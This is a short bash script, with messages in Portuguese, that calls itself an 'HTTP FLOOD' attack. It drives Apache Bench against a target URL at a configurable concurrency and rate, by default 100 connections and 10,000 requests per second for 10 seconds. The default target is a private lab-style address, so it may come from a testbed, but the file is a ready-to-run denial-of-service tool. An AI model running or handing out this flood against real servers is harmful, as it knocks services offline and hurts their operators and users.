#!/bin/bash

TARGET_URL=${1:-"http://10.0.0.10:80/"}
DURATION=${2:-10}
CONCURRENT=${3:-100}
RATE=${4:-10000}

echo "[HTTP FLOOD] Alvo: $TARGET_URL"
echo "[HTTP FLOOD] Duração: ${DURATION}s"
echo "[HTTP FLOOD] Conexões: $CONCURRENT"
echo "[HTTP FLOOD] Taxa: $RATE req/s"

# Usa Apache Bench (ab)
timeout $DURATION ab -n $((RATE * DURATION)) -c $CONCURRENT "$TARGET_URL" 2>&1 | tail -20

echo "[HTTP FLOOD] Ataque finalizado"
